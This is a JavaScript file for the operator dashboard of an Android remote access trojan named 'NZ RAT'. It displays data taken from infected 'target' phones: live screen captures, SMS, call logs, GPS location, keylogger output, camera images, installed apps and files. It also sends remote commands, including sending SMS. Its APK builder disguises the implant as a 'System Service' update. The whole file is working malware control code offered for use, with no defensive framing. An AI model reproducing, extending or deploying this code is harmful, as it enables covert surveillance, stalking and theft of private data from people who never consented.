// ============================================================
// NZ RAT - User Dashboard Logic
// Developer: Nawab Zada Hacker ☠️🦅
// ============================================================

let currentUser = null;
let selectedDeviceId = null;
let devicesRef = null;

// Auth guard
auth.onAuthStateChanged((user) => {
  if (!user) {
    window.location.href = 'index.html';
    return;
  }
  currentUser = user;
  db.ref('users/' + user.uid).once('value').then(snap => {
    const u = snap.val();
    if (!u || u.status !== 'approved') {
      auth.signOut();
      window.location.href = 'index.html';
      return;
    }
    document.getElementById('userName').textContent = u.name || u.email;
    loadDevices();
  });
});

function logout() {
  auth.signOut().then(() => window.location.href = 'index.html');
}

// ---------- SECTIONS ----------
function showSection(name) {
  document.querySelectorAll('[id^="sec-"]').forEach(el => el.classList.add('hidden'));
  document.getElementById('sec-' + name).classList.remove('hidden');

  document.querySelectorAll('.nav-item').forEach(el => el.classList.remove('active'));
  event.currentTarget.classList.add('active');

  const titles = {
    devices: 'Devices',
    control: 'Remote Control',
    sms: 'SMS',
    calls: 'Call Logs',
    files: 'File Manager',
    location: 'Location',
    keylog: 'Keylogger',
    camera: 'Camera',
    apps: 'Installed Apps'
  };
  document.getElementById('pageTitle').textContent = titles[name] || name;
}

// ---------- DEVICES ----------
function loadDevices() {
  const grid = document.getElementById('deviceGrid');
  // Devices are under users/{uid}/devices/{deviceId}
  devicesRef = db.ref('users/' + currentUser.uid + '/devices');
  devicesRef.on('value', (snap) => {
    const devices = snap.val() || {};
    const ids = Object.keys(devices);
    if (ids.length === 0) {
      grid.innerHTML = `<div style="color:#888;padding:40px;text-align:center">
        <p>No devices connected yet.</p>
        <p style="font-size:13px;margin-top:8px">Install the NZ RAT APK on target phone and allow permissions.</p>
      </div>`;
      return;
    }
    grid.innerHTML = ids.map(id => {
      const d = devices[id];
      const online = d.lastSeen && (Date.now() - d.lastSeen < 60000);
      return `
        <div class="device-card" onclick="selectDevice('${id}')">
          <span class="badge">${d.model || 'Android'}</span>
          <h3><span class="status-dot ${online ? 'online' : 'offline'}"></span>${d.model || id.substring(0,8)}</h3>
          <div class="meta">
            Android ${d.androidVersion || '?'}<br>
            Battery: ${d.battery || '?'}%<br>
            IP: ${d.ip || '—'}<br>
            Last: ${d.lastSeen ? new Date(d.lastSeen).toLocaleString() : '—'}
          </div>
        </div>`;
    }).join('');
  });
}

function selectDevice(deviceId) {
  selectedDeviceId = deviceId;
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId).once('value').then(snap => {
    const d = snap.val() || {};
    document.getElementById('selDeviceInfo').innerHTML = `
      <strong>${d.model || deviceId}</strong><br>
      Android ${d.androidVersion || '?'} | Battery ${d.battery || '?'}%<br>
      IP: ${d.ip || '—'}
    `;
    document.getElementById('deviceInfoBox').textContent = JSON.stringify(d, null, 2);
  });

  // Listen for screen frames + status
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/screen').on('value', snap => {
    const data = snap.val();
    const statusEl = document.getElementById('screenStatus');
    if (data) {
      if (statusEl) statusEl.textContent = 'Screen: ' + (data.status || 'idle');
      if (data.frame) {
        const view = document.getElementById('screenView');
        view.innerHTML = `<img src="data:image/jpeg;base64,${data.frame}" alt="screen" style="max-width:100%;max-height:100%;object-fit:contain"/>`;
      }
    }
  });

  // Listen for SMS
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/sms').on('value', snap => {
    const sms = snap.val() || {};
    const tbody = document.querySelector('#smsTable tbody');
    tbody.innerHTML = Object.values(sms).map(s => `
      <tr><td>${s.address || ''}</td><td>${s.body || ''}</td><td>${s.date ? new Date(s.date).toLocaleString() : ''}</td></tr>
    `).join('');
  });

  // Listen for calls
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/calls').on('value', snap => {
    const calls = snap.val() || {};
    const tbody = document.querySelector('#callsTable tbody');
    tbody.innerHTML = Object.values(calls).map(c => `
      <tr><td>${c.number || ''}</td><td>${c.type || ''}</td><td>${c.duration || 0}s</td><td>${c.date ? new Date(c.date).toLocaleString() : ''}</td></tr>
    `).join('');
  });

  // Location
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/location').on('value', snap => {
    const loc = snap.val();
    if (loc) {
      document.getElementById('locationBox').textContent = `Lat: ${loc.lat}\nLng: ${loc.lng}\nAccuracy: ${loc.accuracy || '?'}m\nTime: ${new Date(loc.time).toLocaleString()}`;
      document.getElementById('mapLink').innerHTML = `<a href="https://maps.google.com/?q=${loc.lat},${loc.lng}" target="_blank" style="color:#ff2d55">Open in Google Maps</a>`;
    }
  });

  // Keylog
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/keylog').on('value', snap => {
    const kl = snap.val();
    if (kl) document.getElementById('keylogBox').textContent = typeof kl === 'string' ? kl : JSON.stringify(kl, null, 2);
  });

  // Camera
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/camera').on('value', snap => {
    const cam = snap.val();
    const statusEl = document.getElementById('cameraStatus');
    if (cam) {
      if (statusEl) statusEl.textContent = 'Camera: ' + (cam.status || 'idle');
      if (cam.image) {
        document.getElementById('cameraView').innerHTML = `<img src="data:image/jpeg;base64,${cam.image}" style="max-width:100%;max-height:100%;border-radius:8px;object-fit:contain"/>`;
      }
    }
  });

  // Apps
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/apps').on('value', snap => {
    const apps = snap.val() || {};
    document.getElementById('appsList').innerHTML = Object.values(apps).map(a =>
      `<div style="padding:6px 0;border-bottom:1px solid #1a1a1a">${a.name || a.package} <span style="color:#555">${a.package || ''}</span></div>`
    ).join('');
  });

  // Files
  db.ref('users/' + currentUser.uid + '/devices/' + deviceId + '/files').on('value', snap => {
    const files = snap.val() || {};
    document.getElementById('fileList').innerHTML = Object.values(files).map(f =>
      `<div style="padding:4px 0">${f.isDir ? '📁' : '📄'} ${f.name} ${f.size ? '(' + f.size + ')' : ''}</div>`
    ).join('');
  });

  // Switch to control view
  showSection('control');
  // manually set active nav
  document.querySelectorAll('.nav-item').forEach(el => el.classList.remove('active'));
  document.querySelectorAll('.nav-item')[1].classList.add('active');
}

// ---------- COMMANDS ----------
function sendCmd(cmd, extra = {}) {
  if (!selectedDeviceId) {
    alert('Select a device first');
    return;
  }
  const cmdRef = db.ref('users/' + currentUser.uid + '/devices/' + selectedDeviceId + '/commands').push();
  cmdRef.set({
    cmd: cmd,
    ...extra,
    timestamp: Date.now(),
    status: 'pending'
  });
}

function sendSMS() {
  const to = document.getElementById('smsTo').value.trim();
  const body = document.getElementById('smsBody').value.trim();
  if (!to || !body) { alert('Enter number and message'); return; }
  sendCmd('send_sms', { to, body });
  document.getElementById('smsBody').value = '';
}
// ---------- APK BUILDER ----------
function buildApk() {
  const name = document.getElementById('apkName').value.trim() || 'System Service';
  const pkg = document.getElementById('apkPkg').value.trim() || 'com.system.service.update';
  if (!currentUser) return;

  const buildData = {
    appName: name,
    packageName: pkg,
    ownerUid: currentUser.uid,
    createdAt: Date.now(),
    status: 'ready'
  };

  db.ref('apkBuilds/' + currentUser.uid).push(buildData).then(() => {
    document.getElementById('buildResult').style.display = 'block';
    document.getElementById('outName').textContent = name;
    document.getElementById('outUid').textContent = currentUser.uid;
    document.getElementById('myUid').textContent = currentUser.uid;
    loadBuildHistory();
  });
}

function loadBuildHistory() {
  if (!currentUser) return;
  db.ref('apkBuilds/' + currentUser.uid).limitToLast(10).once('value').then(snap => {
    const builds = snap.val() || {};
    const el = document.getElementById('buildHistory');
    const list = Object.values(builds).reverse();
    if (list.length === 0) {
      el.textContent = 'No builds yet.';
      return;
    }
    el.innerHTML = list.map(b =>
      `<div style="padding:8px 0;border-bottom:1px solid #1a1a1a">
        <strong style="color:#ff2d55">${b.appName}</strong> — ${b.packageName || ''}
        <span style="color:#555;font-size:11px"> ${b.createdAt ? new Date(b.createdAt).toLocaleString() : ''}</span>
      </div>`
    ).join('');
  });
}

// Show UID when builder section opens + check notifications
const origShowSection = typeof showSection === 'function' ? showSection : null;
window.showSection = function(name) {
  document.querySelectorAll('[id^="sec-"]').forEach(el => el.classList.add('hidden'));
  const sec = document.getElementById('sec-' + name);
  if (sec) sec.classList.remove('hidden');

  document.querySelectorAll('.nav-item').forEach(el => el.classList.remove('active'));
  if (typeof event !== 'undefined' && event.currentTarget) event.currentTarget.classList.add('active');

  const titles = {
    devices: 'Devices', control: 'Remote Control', sms: 'SMS', calls: 'Call Logs',
    files: 'File Manager', location: 'Location', keylog: 'Keylogger',
    camera: 'Camera', apps: 'Installed Apps', builder: 'APK Builder'
  };
  const titleEl = document.getElementById('pageTitle');
  if (titleEl) titleEl.textContent = titles[name] || name;

  if (name === 'builder') {
    if (currentUser) {
      const uidEl = document.getElementById('myUid');
      if (uidEl) uidEl.textContent = currentUser.uid;
      loadBuildHistory();
    }
  }
};

// Notification listener (approval message)
auth.onAuthStateChanged(user => {
  if (!user) return;
  db.ref('notifications/' + user.uid).on('child_added', snap => {
    const n = snap.val();
    if (n && !n.read) {
      // Show toast
      const toast = document.createElement('div');
      toast.style.cssText = 'position:fixed;top:20px;right:20px;background:#111;border:1px solid #00c853;color:#00c853;padding:14px 20px;border-radius:8px;z-index:9999;font-size:14px;max-width:320px;box-shadow:0 0 20px rgba(0,200,83,0.3)';
      toast.innerHTML = '✅ ' + (n.message || 'Your request was accepted. You can use NZ RAT now.');
      document.body.appendChild(toast);
      setTimeout(() => toast.remove(), 8000);
      snap.ref.update({ read: true });
    }
  });
});
